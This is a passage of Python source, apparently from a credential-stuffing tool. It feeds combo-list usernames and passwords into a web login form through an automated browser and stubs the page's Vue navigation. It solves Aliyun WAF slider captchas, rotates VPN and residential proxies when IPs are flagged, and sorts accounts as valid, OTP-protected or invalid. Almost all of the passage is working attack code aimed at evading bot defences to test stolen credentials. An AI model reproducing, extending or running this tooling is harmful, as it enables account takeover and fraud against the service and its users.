            if not _USING_PATCHRIGHT:
                vue_res = await asyncio.wait_for(page.evaluate(_vue_js, [user, passw]), timeout=6.0)
                if vue_res == 'CLIENT_INVALID':
                    return 'INVALID', {'message': 'Client_InvalidLengthOrFormat'}
                vue_submitted = (vue_res == 'OK')

        _skip_initial_submit = False
        if not vue_submitted:
            if _USING_PATCHRIGHT:
                try:
                    _st_pre_f = await page.evaluate(_SLIDER_STATE_JS)
                    if _st_pre_f and _st_pre_f.get('vis'):
                        api_result["had_waf"] = True
                        _skip_initial_submit = True
                except Exception:
                    pass
            if not _skip_initial_submit:
                inputs = await page.query_selector_all('input')
                if len(inputs) < 2:
                    return 'ERR', {'message': 'input_elements_not_found'}
                email_input = await page.query_selector('input[type="text"], input[type="email"]') or inputs[0]
                pwd_input = await page.query_selector('input[type="password"]') or inputs[1]
                if _USING_PATCHRIGHT:
                    _STUB_VUE_JUMP_JS = """() => {
                        let el = document.querySelector('.content-but');
                        while (el) {
                            if (el.__vue__ && el.__vue__.submit) {
                                el.__vue__.jump = function() {};
                                if (el.__vue__.$router) el.__vue__.$router.push = function() {};
                                return true;
                            }
                            el = el.parentElement;
                        }
                        return !!(document.querySelector('input[type="password"]') && document.querySelector('.content-but')?.__vue__);
                    }"""
                    _VUE_MOUNTED_JS = """() => {
                        if (!document.querySelector('input[type="password"]')) return false;
                        let el = document.querySelector('.content-but');
                        while (el) {
                            if (el.__vue__ && el.__vue__.submit) return true;
                            el = el.parentElement;
                        }
                        return !!(document.querySelector('.content-but')?.__vue__);
                    }"""
                    async def _pr_fill_and_submit():
                        nonlocal email_input, pwd_input, _skip_initial_submit
                        if (not getattr(page, '_obv_warmed', False)) and hasattr(page, 'wait_for_load_state'):
                            _vue_ready = False
                            with contextlib.suppress(Exception):
                                _vue_ready = bool(await page.evaluate(_VUE_MOUNTED_JS))
                            if not _vue_ready:
                                with contextlib.suppress(Exception):
                                    await page.wait_for_load_state('load', timeout=2500)
                                with contextlib.suppress(Exception):
                                    _vue_ready = bool(await page.evaluate(_VUE_MOUNTED_JS))
                                if not _vue_ready:
                                    with contextlib.suppress(Exception):
                                        await page.wait_for_load_state('networkidle', timeout=700)
                        with contextlib.suppress(Exception):
                            await page.evaluate(_STUB_VUE_JUMP_JS)
                        _flk = fill_lock if fill_lock is not None else (_get_win_fill_lock() if _PLAT.get('is_win') else contextlib.nullcontext())
                        for _ftry in range(2):
                            if _ftry > 0 and (req_sent.is_set() or resp_event.is_set() or api_result["had_waf"] or api_result["json"]):
                                return 'SUBMITTED'
                            async with _flk:
                                if _ftry > 0:
                                    inputs_cur = await page.query_selector_all('input')
                                    if len(inputs_cur) >= 2:
                                        email_input = await page.query_selector('input[type="text"], input[type="email"]') or inputs_cur[0]
                                        pwd_input = await page.query_selector('input[type="password"]') or inputs_cur[1]
                                if bring_front and hasattr(page, 'bring_to_front'):
                                    with contextlib.suppress(Exception):
                                        await page.bring_to_front()
                                if hasattr(email_input, 'evaluate') and hasattr(page, 'keyboard') and hasattr(page.keyboard, 'insert_text'):
                                    await email_input.evaluate("el => { el.focus(); if (el.setSelectionRange) el.setSelectionRange(0, (el.value||'').length); else if (el.select) el.select(); }")
                                    await page.keyboard.insert_text(user)
                                    await pwd_input.evaluate("el => { el.focus(); if (el.setSelectionRange) el.setSelectionRange(0, (el.value||'').length); else if (el.select) el.select(); }")
                                    await page.keyboard.insert_text(passw)
                                else:
                                    await email_input.fill(user)
                                    await pwd_input.fill(passw)
                                await asyncio.sleep(0.02 if _ftry == 0 else 0.06)
                                if not await _inputs_match():
                                    if _ftry == 1:
                                        return 'INPUT_NOT_READY'
                                    continue
                                btn = await page.query_selector('.content-but')
                                if btn:
                                    _cls = (await btn.get_attribute('class')) or ''
                                    if 'content-but-no' in _cls:
                                        for _ in range(6):
                                            try:
                                                if await page.evaluate(_client_err_js, [user, passw]):
                                                    with contextlib.suppress(Exception):
                                                        page._obv_warmed = True
                                                    return 'CLIENT_INVALID_FMT'
                                            except Exception:
                                                break
                                            await asyncio.sleep(0.04)
                                            _cls = (await btn.get_attribute('class')) or ''
                                            if 'content-but-no' not in _cls:
                                                break
                                    async def _click_btn():
                                        try:
                                            await btn.click(timeout=2500, no_wait_after=True)
                                        except TypeError:
                                            await btn.click(timeout=2500)
                                    with contextlib.suppress(Exception):
                                        await page.evaluate(_DISMISS_NOTICE_JS)
                                    try:
                                        await _click_btn()
                                    except Exception:
                                        if req_sent.is_set() or resp_event.is_set() or api_result["had_waf"] or api_result["json"]:
                                            break
                                        _dismissed = False
                                        with contextlib.suppress(Exception):
                                            _dismissed = bool(await page.evaluate(_DISMISS_NOTICE_JS))
                                        if _dismissed:
                                            try:
                                                await _click_btn()
                                                break
                                            except Exception:
                                                if req_sent.is_set() or resp_event.is_set() or api_result["had_waf"] or api_result["json"]:
                                                    break
                                        _st_clk = await page.evaluate(_SLIDER_STATE_JS)
                                        if _st_clk and _st_clk.get('vis'):
                                            api_result["had_waf"] = True
                                            _skip_initial_submit = True
                                        elif _ftry < 1:
                                            continue
                                        else:
                                            raise
                                else:
                                    await page.keyboard.press('Enter')
                                break
                        with contextlib.suppress(Exception):
                            page._obv_warmed = True
                        return 'SUBMITTED'
                    _pr_sub = await _pr_fill_and_submit()
                    if _pr_sub == 'CLIENT_INVALID_FMT':
                        return 'INVALID', {'message': 'Client_InvalidLengthOrFormat'}
                    if _pr_sub == 'INPUT_NOT_READY':
                        return 'ERR', {'message': 'form_input_not_ready'}
                else:
                    await email_input.click()
                    await asyncio.sleep(0.08)
                    await page.evaluate("el => { el.value = ''; }", email_input)
                    for ch in user:
                        await page.keyboard.type(ch)
                        await asyncio.sleep(0.01)
                    await page.evaluate("""el => {
                        if (el) {
                            el.dispatchEvent(new Event('input', {bubbles:true}));
                            el.dispatchEvent(new Event('blur', {bubbles:true}));
                        }
                    }""", email_input)
                    await asyncio.sleep(0.05)
                    await pwd_input.click()
                    await asyncio.sleep(0.08)
                    await page.evaluate("el => { el.value = ''; }", pwd_input)
                    for ch in passw:
                        await page.keyboard.type(ch)
                        await asyncio.sleep(0.01)
                    await page.evaluate("""el => {
                        if (el) {
                            el.dispatchEvent(new Event('input', {bubbles:true}));
                            el.dispatchEvent(new Event('blur', {bubbles:true}));
                        }
                    }""", pwd_input)
                    await asyncio.sleep(0.05)
                    btn = await page.query_selector('.content-but')
                    if btn: await btn.click()
                    else: await page.keyboard.press('Enter')

        async def _wait_req_or_early_slider(max_s: float = 1.5) -> str:
            dl = time.monotonic() + max(0.0, max_s)
            while True:
                if req_sent.is_set() or resp_event.is_set():
                    return ''
                rem = dl - time.monotonic()
                if rem <= 0:
                    return ''
                try:
                    await asyncio.wait_for(req_sent.wait(), timeout=min(0.14, rem))
                    return ''
                except asyncio.TimeoutError:
                    pass
                if req_sent.is_set() or resp_event.is_set():
                    return ''
                try:
                    _st_q = await page.evaluate(_SLIDER_STATE_JS)
                    if _st_q and _st_q.get('vis'):
                        return 'SLIDER'
                    if await page.evaluate(_client_err_js, [user, passw]):
                        return 'CLIENT_ERR'
                except Exception:
                    pass
                if time.monotonic() >= dl:
                    return ''

        # 3. Fast client-validation + early slider check (avoid 1.5s blind sleep if slider/client-err popped before POST)
        _early_wait_tag = ''
        if not _skip_initial_submit:
            _early_wait_tag = await _wait_req_or_early_slider(1.5)
        if _early_wait_tag == 'CLIENT_ERR' and not req_sent.is_set() and not resp_event.is_set() and not api_result["json"] and not api_result["had_waf"]:
            return 'INVALID', {'message': 'Client_InvalidPasswordRule'}
        _early_slider = bool(_skip_initial_submit or _early_wait_tag == 'SLIDER')
        if not _early_slider and not req_sent.is_set() and not resp_event.is_set() and not api_result["json"] and not api_result["had_waf"] and not api_result["proxy_err"]:
            try:
                if _USING_PATCHRIGHT and not vue_submitted and not await _inputs_match():
                    _pr_sub2 = await _pr_fill_and_submit()
                    if _pr_sub2 == 'CLIENT_INVALID_FMT':
                        return 'INVALID', {'message': 'Client_InvalidLengthOrFormat'}
                    if _pr_sub2 == 'INPUT_NOT_READY':
                        return 'ERR', {'message': 'form_input_not_ready'}
                    if not _skip_initial_submit and not req_sent.is_set() and not resp_event.is_set():
                        with contextlib.suppress(asyncio.TimeoutError):
                            await asyncio.wait_for(req_sent.wait(), timeout=1.5)
                if not req_sent.is_set() and not resp_event.is_set() and not api_result["json"] and not api_result["had_waf"]:
                    if _USING_PATCHRIGHT and not vue_submitted and not await _inputs_match():
                        return 'ERR', {'message': 'form_input_not_ready'}
                    if await page.evaluate(_client_err_js, [user, passw]):
                        return 'INVALID', {'message': 'Client_InvalidPasswordRule'}
                _st_pre = await page.evaluate(_SLIDER_STATE_JS)
                _early_slider = bool(_st_pre and _st_pre.get('vis'))
            except Exception:
                pass

        async def _wait_resp_or_slider(pre_s: float, t_base: float, post_s: float | None = None) -> bool:
            """Wait for resp_event while catching late pre-POST Aliyun sliders within ~0.2s."""
            dl_pre = time.monotonic() + max(0.0, pre_s)
            while not resp_event.is_set() and not req_sent.is_set():
                rem = dl_pre - time.monotonic()
                if rem <= 0:
                    break
                with contextlib.suppress(asyncio.TimeoutError):
                    await asyncio.wait_for(resp_event.wait(), timeout=min(0.20, rem))
                if resp_event.is_set() or req_sent.is_set():
                    break
                try:
                    _st_m = await page.evaluate(_SLIDER_STATE_JS)
                    if _st_m and _st_m.get('vis'):
                        return True
                except Exception:
                    pass
            if not resp_event.is_set() and req_sent.is_set():
                _rem_s = post_s if post_s is not None else max(1.5, _PERF.adaptive_wait_s(True) - (time.monotonic() - t_base))
                if _rem_s > 0:
                    with contextlib.suppress(asyncio.TimeoutError):
                        await asyncio.wait_for(resp_event.wait(), timeout=_rem_s)
            return False

        # Adaptive timeout: skip straight to slider if frontend already opened it; extend only when POST launched mid-wait
        t_resp0 = time.monotonic()
        if not _early_slider and not resp_event.is_set():
            was_sent_pre = req_sent.is_set()
            _resp_wait_s = _PERF.adaptive_wait_s(was_sent_pre)
            if await _wait_resp_or_slider(_resp_wait_s, t_resp0, post_s=(_resp_wait_s if was_sent_pre else None)):
                _early_slider = True
        _wait_dt = time.monotonic() - t_resp0
        if api_result["had_waf"] or _early_slider:
            _PERF.record_stall('waf', _wait_dt)
        elif api_result["proxy_err"] or _wait_dt >= 4.5:
            _PERF.record_stall('proxy', _wait_dt)
        if api_result["proxy_407"] and not api_result["json"]:
            return 'ERR', {'message': '407_TRAFFIC_EXHAUSTED', 'proxy_407': True}
        if api_result["proxy_err"] and not api_result["had_waf"] and not api_result["json"]:
            return _proxy_err_res()

        drag_count = 0
        did_resubmit_ok = False
        slider_solve_failed = False
        if not api_result["json"]:
            for _ in range(2):
                if api_result["waf_blocked"]:
                    break
                if api_result["had_waf"]:
                    sl_wait_ms = 9000 if _USING_PATCHRIGHT else 2500
                    if api_result["waf_html"]:
                        try:
                            _dom_st = await page.evaluate("""() => ({
                                thumb: !!(document.querySelector('#aliyunCaptcha-sliding-slider, .btn_slide, [id*="sliding-slider"]')),
                                nc: !!(document.querySelector('[id*="sliding"], #waf_nc_block, script[src*="nocaptcha"], script[src*="awsc"]'))
                            })""")
                            if isinstance(_dom_st, dict):
                                sl_wait_ms = (12500 if _USING_PATCHRIGHT else 3500) if (_dom_st.get('thumb') or _dom_st.get('nc')) else (5000 if _USING_PATCHRIGHT else 1200)
                            else:
                                sl_wait_ms = (12500 if _USING_PATCHRIGHT else 3500) if _dom_st else (5000 if _USING_PATCHRIGHT else 1200)
                        except Exception:
                            sl_wait_ms = 5000 if _USING_PATCHRIGHT else 1500
                    try:
                        await page.wait_for_selector(
                            '#aliyunCaptcha-sliding-slider, .btn_slide, [id*="sliding-slider"], .nc_scale, #waf_nc_block',
                            state='visible', timeout=sl_wait_ms
                        )
                    except Exception:
                        pass
                if api_result["json"]:
                    break
                st_sl = await page.evaluate(_SLIDER_STATE_JS)
                if not (st_sl and st_sl.get('vis')):
                    break
                drag_count += 1
                did_resubmit_ok = False
                dbg(f"w{wid:02d} Aliyun slider ({user}), solving...")
                req_sent.clear()
                resp_event.clear()
                api_result["had_waf"] = False
                _eff_drag_lock = drag_lock or waf_lock
                with contextlib.suppress(Exception):
                    page._waf_f011 = False
                    page._waf_f001 = False
                    page._waf_f010 = False
                ok_waf = await solve_waf(page, ctx, drag_lock=_eff_drag_lock, bring_front=bring_front)
                if not ok_waf:
                    if getattr(page, '_waf_f011', False):
                        return 'WAF', {'message': 'waf_f011', 'waf_f011': True}
                    if getattr(page, '_waf_f010', False):
                        return 'WAF', {'message': 'waf_f010', 'waf_f010': True}
                    if getattr(page, '_waf_f001', False):
                        return 'WAF', {'message': 'waf_slider_f001', 'waf_f001': True}
                    slider_solve_failed = True
                    break
                # Check NEW response that may have arrived during solve_waf
                if api_result["proxy_407"] and not api_result["json"]:
                    return 'ERR', {'message': '407_TRAFFIC_EXHAUSTED', 'proxy_407': True}
                if api_result["proxy_err"] and not api_result["had_waf"] and not api_result["json"]:
                    return _proxy_err_res()
                if api_result["json"] or api_result["had_waf"]:
                    break
                await _wait_req_or_resp(req_sent, resp_event, timeout_s=(1.8 if api_result["waf_html"] else (1.2 if _METER_PROXY is not None else 0.8)))
                if api_result["proxy_407"] and not api_result["json"]:
                    return 'ERR', {'message': '407_TRAFFIC_EXHAUSTED', 'proxy_407': True}
                if api_result["proxy_err"] and not api_result["had_waf"] and not api_result["json"]:
                    return _proxy_err_res()
                if not api_result["json"] and not api_result["had_waf"]:
                    if req_sent.is_set():
                        # Captcha callback already auto-dispatched the login POST; wait for its response without double-submitting
                        did_resubmit_ok = True
                        _post_wait_s = _PERF.adaptive_wait_s(True)
                        await _wait_resp_or_slider(_post_wait_s, time.monotonic(), post_s=_post_wait_s)
                    else:
                        req_sent.clear()
                        did_resubmit = False
                        if vue_submitted:
                            r2 = await asyncio.wait_for(page.evaluate(_vue_js, [user, passw]), timeout=6.0)
                            if r2 == 'CLIENT_INVALID':
                                return 'INVALID', {'message': 'Client_InvalidLengthOrFormat'}
                            did_resubmit = (r2 == 'OK')
                        else:
                            await page.evaluate("""() => {
                                let el = document.querySelector('.content-but');
                                while (el) {
                                    if (el.__vue__ && el.__vue__.submit) {
                                        el.__vue__.jump = function() {};
                                        if (el.__vue__.$router) el.__vue__.$router.push = function() {};
                                        el.__vue__.submitState = false;
                                        el.__vue__.submitforbiden = false;
                                        break;
                                    }
                                    el = el.parentElement;
                                }
                            }""")
                            btn = await page.query_selector('.content-but')
                            _rflk = fill_lock if fill_lock is not None else (_get_win_fill_lock() if _PLAT.get('is_win') else contextlib.nullcontext())
                            async with _rflk:
                                if btn:
                                    try:
                                        await btn.click(timeout=3000)
                                        did_resubmit = True
                                    except Exception:
                                        did_resubmit = False
                                else:
                                    await page.keyboard.press('Enter')
                                    did_resubmit = True
                        if not did_resubmit:
                            return 'WAF', {'message': 'waf_challenge_unsolved'}
                        did_resubmit_ok = True
                        await _wait_req_or_early_slider(1.5)
                        if not req_sent.is_set() and not resp_event.is_set() and not api_result["json"] and not api_result["had_waf"] and not api_result["proxy_err"]:
                            try:
                                if _USING_PATCHRIGHT and not vue_submitted and not await _inputs_match():
                                    return 'ERR', {'message': 'form_input_not_ready'}
                                if await page.evaluate(_client_err_js, [user, passw]):
                                    return 'INVALID', {'message': 'Client_InvalidPasswordRule'}
                            except Exception:
                                pass
                        _post_wait_s2 = _PERF.adaptive_wait_s(True)
                        await _wait_resp_or_slider(_post_wait_s2, time.monotonic(), post_s=_post_wait_s2)
                if api_result["proxy_407"] and not api_result["json"]:
                    return 'ERR', {'message': '407_TRAFFIC_EXHAUSTED', 'proxy_407': True}
                if api_result["proxy_err"] and not api_result["had_waf"] and not api_result["json"]:
                    return _proxy_err_res()
                if api_result["json"] or api_result["had_waf"]:
                    break  # ponytail: 405 right after solved slider = flagged IP; rotate immediately instead of 2nd slow drag

        res_json = api_result["json"]
        if not res_json:
            if api_result["waf_blocked"]:
                return 'WAF', {'message': 'waf_ip_blocked'}
            if api_result["had_waf"] or (drag_count > 0 and not did_resubmit_ok):
                if drag_count > 0 and did_resubmit_ok and not slider_solve_failed and api_result["had_waf"]:
                    return 'WAF', {'message': 'waf_post_405'}
                return 'WAF', {'message': 'waf_challenge_unsolved'}
            if not req_sent.is_set():
                try:
                    if _USING_PATCHRIGHT and not vue_submitted and not await _inputs_match():
                        return 'ERR', {'message': 'form_input_not_ready'}
                    if await page.evaluate(_client_err_js, [user, passw]):
                        return 'INVALID', {'message': 'Client_InvalidPasswordRule'}
                except Exception:
                    pass
            return 'ERR', {'message': 'timeout_waiting_response'}

        # 4. Decrypt payload data if encrypted (VALID / OTP)
        if isinstance(res_json.get('data'), str) and len(res_json['data']) > 20:
            decrypted = decrypt_payload(res_json['data'])
            if decrypted:
                try:
                    res_json['decrypted_data'] = json.loads(decrypted)
                except Exception:
                    pass
        elif isinstance(res_json.get('data'), dict):
            res_json['decrypted_data'] = res_json['data']

        kind = classify(res_json)
        if req_sent.is_set() or res_json:
            page._obv_warmed = True
        if isinstance(res_json, dict) and drag_count > 0:
            res_json['_waf_drag'] = drag_count
        return kind, res_json

    except Exception as e:
        dbg(f"w{wid} login error: {e}")
        return 'ERR', {'message': str(e)}
    finally:
        for ev_n, fn in (("request", on_req), ("response", on_resp), ("requestfailed", on_req_fail)):
            try:
                page.remove_listener(ev_n, fn)
            except Exception:
                pass

_STATIC_CACHE = {}  # url -> (status, headers, body_bytes)
_CACHE_LOCKS: dict[str, asyncio.Lock] = {}
_CACHE_DIRTY = 0
_UNCACHEABLE_URLS: set[str] = set()
_UNCACHEABLE_MAX = 512
_STATUS_FLUSH_CB = None
_BATCH_REFILL_CB = None

class _TrackQueue(asyncio.Queue):
    def __init__(self, refill_eof: bool = True, low_wm: int = 50):
        super().__init__()
        self.pending = 0
        self.refill_eof = bool(refill_eof)
        self.low_wm = max(1, int(low_wm))
        self.refill_evt = asyncio.Event()
        self.low_evt = asyncio.Event()

    def put_nowait(self, item):
        super().put_nowait(item)
        self.pending += 1

    def task_done(self):
        self.pending = max(0, self.pending - 1)
        super().task_done()

async def _pull_batch_refill(cb, combo_q, stats_d: dict, lock: asyncio.Lock, vpn_coord=None, vpnpool_cfg: dict | None = None) -> int:
    """Pull next combo batch into live queue without tearing down Chrome or proxy leases."""
    if cb is None or getattr(combo_q, 'refill_eof', True):
        return 0
    if (vpn_coord and vpn_coord.ovpn_failed) or (vpnpool_cfg and vpnpool_cfg.get('api_lease_dead')):
        combo_q.refill_eof = True
        combo_q.refill_evt.set()
        return -1
    async with lock:
        if getattr(combo_q, 'refill_eof', True):
            return 0
        try:
            res = cb()
            if inspect.isawaitable(res):
                res = await res
        except Exception as _rb_ex:
            dbg(f"batch refill cb err: {_rb_ex}")
            res = None
        new_items = list(res) if res else []
        if new_items:
            for _it in new_items:
                combo_q.put_nowait(_it)
            stats_d['total'] = stats_d.get('total', 0) + len(new_items)
            combo_q.refill_evt.set()
            return len(new_items)
        combo_q.refill_eof = True
        combo_q.refill_evt.set()
        return -1
_PROXY_FAILS: dict[tuple[str, str], int] = {}
_PROXY_WAF_STREAK: dict[tuple[str, str], int] = {}
_PROXY_F010_HITS: dict[tuple[str, str], int] = {}
_PROXY_LOAD: dict[str, int] = {}

def _calc_multi_vpn_slots(workers: int) -> int:
    w = max(1, int(workers))
    return min(48, w)

def _calc_gw_lease_slots(workers: int) -> int:
    """Request +1 spare GW tunnel only for 2-3 workers; 4+ workers run 1:1 so 30+ node fleets fit capacity."""
    base = _calc_multi_vpn_slots(workers)
    return min(48, base + (1 if 2 <= base <= 3 else 0))
_LEASED_PROXIES_MEM: list[str] = []
_GW_DIRECT_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))
_VPNPOOL_CFG: dict = {
    'sh': '', 'started': False, 'out_file': '', 'lock': None,
    'cooldown': {}, 'rotating': set(), 'tasks': set(),
    'api_url': '', 'api_token': '', 'api_lease_id': '', 'api_lease_dead': False,
    'exit_reason': '', 'lease_mode': 'vpn', 'slot_modes': [],
    'proxy_urls': {}, 'dead_proxies': set(), 'dead_until': {}, 'rot_503': {}, 'rot_502': {}, 'rot_waf_blk': {},
}

def _usable_gw_slot_count(pool: list | None) -> int:
    """Count non-dead, non-rotating proxy slots currently usable in pool."""
    if not pool:
        return 0
    rot_set = _VPNPOOL_CFG.get('rotating') or set()
    dead_set = _VPNPOOL_CFG.get('dead_proxies') or set()
    cnt = 0
    for p_item in pool:
        ppk = _proxy_key(p_item)
        if ppk[0] in rot_set or ppk in rot_set or ppk[0] in dead_set or ppk in dead_set:
            continue
        cnt += 1
    return cnt

def _has_gw_slot_in_state(pool: list | None, *, rotating: bool = True, dead: bool = True) -> bool:
    """Return True iff any pool slot is currently in rotating and/or dead_proxies."""
    if not pool:
        return False
    rot_set = (_VPNPOOL_CFG.get('rotating') or set()) if rotating else ()
    dead_set = (_VPNPOOL_CFG.get('dead_proxies') or set()) if dead else ()
    for p_item in pool:
        ppk = _proxy_key(p_item)
        if rotating and (ppk[0] in rot_set or ppk in rot_set):
            return True
        if dead and (ppk[0] in dead_set or ppk in dead_set):
            return True
    return False

def _can_rotate_waf_blocked(pool: list | None, fails: int = 0) -> bool:
    """Allow waf_blocked rotation when >1 slot usable, no slot rotating/dead, or lone slot 3x-blocked (>=15) with none rotating."""
    if not pool:
        return False
    if _usable_gw_slot_count(pool) > 1 or not _has_gw_slot_in_state(pool, rotating=True, dead=True):
        return True
    return fails >= 15 and not _has_gw_slot_in_state(pool, rotating=True, dead=False)

def _prune_expired_dead_proxies(now_t: float | None = None) -> int:
    """Release temporarily quarantined slots whose cooldown TTL has expired."""
    dead_until = _VPNPOOL_CFG.get('dead_until')
    dead_set = _VPNPOOL_CFG.get('dead_proxies')
    if not isinstance(dead_until, dict) or not dead_until:
        return 0
    nw = time.monotonic() if now_t is None else float(now_t)
    expired = [k for k, exp in list(dead_until.items()) if float(exp) <= nw]
    for k in expired:
        dead_until.pop(k, None)
        if isinstance(dead_set, set):
            dead_set.discard(k)
    return len(expired)

def _sync_vpnpool_heartbeat(hres: dict | None, live_pool: list | None = None) -> tuple[int, int]:
    """Sync alive and dead gateway lease slots returned by /heartbeat without dropping DI metered slots."""
    if not isinstance(hres, dict):
        return 0, 0
    alive_raw = hres.get('proxies')
    dead_raw = hres.get('dead_proxies')
    if not isinstance(alive_raw, list) and not isinstance(dead_raw, list):
        return 0, 0
    dead_set = _VPNPOOL_CFG.setdefault('dead_proxies', set())
    dead_until = _VPNPOOL_CFG.setdefault('dead_until', {})
    rot_503 = _VPNPOOL_CFG.setdefault('rot_503', {})
    rot_set = _VPNPOOL_CFG.setdefault('rotating', set())
    proxy_urls = _VPNPOOL_CFG.setdefault('proxy_urls', {})
    known_srvs = {k[0] if isinstance(k, tuple) else k for k in proxy_urls}
    known_srvs.update(k[0] if isinstance(k, tuple) else k for k in dead_set)
    pool_by_srv: dict[str, list[dict]] = {}
    for p_item in (live_pool or ()):
        if isinstance(p_item, dict) and p_item.get('server') and not _is_metered_slot_url(p_item):
            srv_p = str(p_item['server'])
            known_srvs.add(srv_p)
            pool_by_srv.setdefault(srv_p, []).append(p_item)
    recovered = 0
    quarantined = 0
    for raw_u in (alive_raw or ()):
        raw_s = str(raw_u or '').strip()
        if not raw_s:
            continue
        pu = parse_proxy(raw_s)
        if not pu:
            continue
        pk = _proxy_key(pu)
        srv = pk[0]
        if known_srvs and srv not in known_srvs:
            continue
        if _is_metered_slot_url(pu):
            continue
        was_dead = (pk in dead_set) or (srv in dead_set) or any(isinstance(dk, tuple) and dk[0] == srv for dk in dead_set)
        for dk in [k for k in list(dead_set) if k == pk or k == srv or (isinstance(k, tuple) and k[0] == srv)]:
            dead_set.discard(dk)
        for dk in [k for k in list(dead_until) if k == pk or k == srv or (isinstance(k, tuple) and k[0] == srv)]:
            dead_until.pop(dk, None)
        for rk in [k for k in list(rot_503) if k == pk or k == srv or (isinstance(k, tuple) and k[0] == srv)]:
            rot_503.pop(rk, None)
        rot_502_map = _VPNPOOL_CFG.get('rot_502')
        if isinstance(rot_502_map, dict):
            for rk in [k for k in list(rot_502_map) if k == pk or k == srv or (isinstance(k, tuple) and k[0] == srv)]:
                rot_502_map.pop(rk, None)
        rot_wb_map = _VPNPOOL_CFG.get('rot_waf_blk')
        if isinstance(rot_wb_map, dict):
            for rk in [k for k in list(rot_wb_map) if k == pk or k == srv or (isinstance(k, tuple) and k[0] == srv)]:
                rot_wb_map.pop(rk, None)
        for old_k in [k for k in list(proxy_urls) if isinstance(k, tuple) and k[0] == srv and k != pk]:
            proxy_urls.pop(old_k, None)
        proxy_urls[pk] = raw_s
        for p_item in pool_by_srv.get(srv, ()):
            if pu.get('username'):
                p_item['username'] = pu['username']
            else:
                p_item.pop('username', None)
            p_item['password'] = pu.get('password') or ''
        if was_dead:
            for fk in [k for k in list(_PROXY_FAILS) if isinstance(k, tuple) and k[0] == srv]:
                _PROXY_FAILS.pop(fk, None)
            for wk in [k for k in list(_PROXY_WAF_STREAK) if isinstance(k, tuple) and k[0] == srv]:
                _PROXY_WAF_STREAK.pop(wk, None)
            for fk10 in [k for k in list(_PROXY_F010_HITS) if isinstance(k, tuple) and k[0] == srv]:
                _PROXY_F010_HITS.pop(fk10, None)
            _PROXY_FAILS[pk] = 0
            recovered += 1
            port_lbl = srv.rsplit(':', 1)[-1].split('/', 1)[0] if ':' in srv else srv
            _LIVE_LOGS.append(f" {c(GREEN)}*{W}  {c(GREEN)}API slot #{port_lbl} recovered ✓{W}")
    now_t = time.monotonic()
    for raw_d in (dead_raw or ()):
        raw_ds = str(raw_d or '').strip()
        if not raw_ds:
            continue
        pd = parse_proxy(raw_ds)
        if not pd:
            continue
        dk = _proxy_key(pd)
        dsrv = dk[0]
        if known_srvs and dsrv not in known_srvs:
            continue
        if _is_metered_slot_url(pd) or dk in rot_set or dsrv in rot_set:
            continue
        if dk not in dead_set and dsrv not in dead_set:
            quarantined += 1
        dead_set.add(dk)
        dead_until[dk] = max(float(dead_until.get(dk, 0.0)), now_t + 25.0)
        if dk not in proxy_urls:
            proxy_urls[dk] = raw_ds
    return recovered, quarantined

def _is_metered_slot_url(px) -> bool:
    """Return True iff proxy URL string or proxy dict targets the active _LocalMeteringProxy."""
    mp = globals().get('_METER_PROXY')
    if mp is None or not getattr(mp, 'port', 0) or not px:
        return False
    raw = px.get('server', '') if isinstance(px, dict) else str(px)
    if not raw:
        return False
    try:
        sp = urllib.parse.urlsplit(raw if '://' in raw else f'http://{raw}')
        host = (sp.hostname or '').strip('[]').lower()
        return host in ('127.0.0.1', 'localhost') and int(sp.port or 0) == int(mp.port)
    except Exception:
        return False

def _attach_meter_traffic(payload: dict, mp=None) -> dict | None:
    """Attach monotonic traffic_total and atomic traffic_delta to broker request payload."""
    m = mp if mp is not None else globals().get('_METER_PROXY')
    if m is None:
        return None
    payload['traffic_total'] = m.get_traffic_total()
    td = m.take_delta()
    if td['tx'] or td['rx']:
        payload['traffic_delta'] = td
    return td

def _rollback_meter_traffic(delta: dict | None, mp=None) -> None:
    m = mp if mp is not None else globals().get('_METER_PROXY')
    if m is not None and delta:
        m.rollback_delta(delta)

def _handle_broker_response_signal(code: int, res: dict | None, *, source: str = '') -> str:
    """Inspect broker response for quota_exceeded (403) or promote_to_vpn (200 heartbeat)."""
    if not isinstance(res, dict):
        return ''
    reason = ''
    if code == 403 and str(res.get('error_code') or '').strip().lower() == 'quota_exceeded':
        reason = 'quota_exceeded'
    elif code == 200 and source == 'heartbeat' and bool(res.get('promote_to_vpn')):
        reason = 'promote_to_vpn'
    if not reason:
        return ''
    stats['exit_reason'] = reason
    _VPNPOOL_CFG['exit_reason'] = reason
    _VPNPOOL_CFG['api_lease_dead'] = True
    if reason == 'quota_exceeded':
        stats['status'] = 'QUOTA_EXCEEDED'
        _LIVE_LOGS.append(f" {c(RED)}!{W}  {c(RED)}Metered quota exceeded ({source or 'broker'}) — clean shutdown{W}")
    else:
        stats['status'] = 'PROMOTE_TO_VPN'
        _LIVE_LOGS.append(f" {c(GREEN)}*{W}  {c(GREEN)}VPN slots freed — promoting to VPN (clean restart){W}")
    cb = globals().get('_STATUS_FLUSH_CB')
    if callable(cb):
        try:
            cb()
        except Exception:
            pass
    return reason

def _resolve_lease_slot_modes(proxies: list[str], res_l: dict | None) -> tuple[list[str], str]:
    """Resolve per-slot modes ('vpn' | 'dataimpulse') and aggregate lease mode from /lease response."""
    res = res_l if isinstance(res_l, dict) else {}
    n = len(proxies)
    raw_modes = res.get('slot_modes')
    if isinstance(raw_modes, list) and len(raw_modes) == n:
        modes = ['dataimpulse' if str(m or '').strip().lower() == 'dataimpulse' else 'vpn' for m in raw_modes]
    else:
        raw_mode = str(res.get('mode') or '').strip().lower()
        def_m = 'dataimpulse' if (raw_mode == 'dataimpulse' or bool(res.get('metered'))) else 'vpn'
        modes = [def_m] * n
    has_di = any(m == 'dataimpulse' for m in modes)
    has_vpn = any(m != 'dataimpulse' for m in modes)
    raw_mode = str(res.get('mode') or '').strip().lower()
    if raw_mode in ('vpn', 'hybrid', 'dataimpulse'):
        lease_mode = raw_mode
    else:
        lease_mode = 'hybrid' if (has_di and has_vpn) else ('dataimpulse' if has_di else 'vpn')
    return modes, lease_mode

async def _apply_lease_metering(raw_proxies: list[str], res_l: dict | None) -> tuple[list[str], list[str], str]:
    """Register only 'dataimpulse' slots with _LocalMeteringProxy; keep 'vpn' slots direct to gateway."""
    global _METER_PROXY
    slot_modes, lease_mode = _resolve_lease_slot_modes(raw_proxies, res_l)
    has_di = any(m == 'dataimpulse' for m in slot_modes)
    has_vpn = any(m != 'dataimpulse' for m in slot_modes)
    if has_di:
        if _METER_PROXY is not None:
            await _METER_PROXY.stop()
        _METER_PROXY = _LocalMeteringProxy()
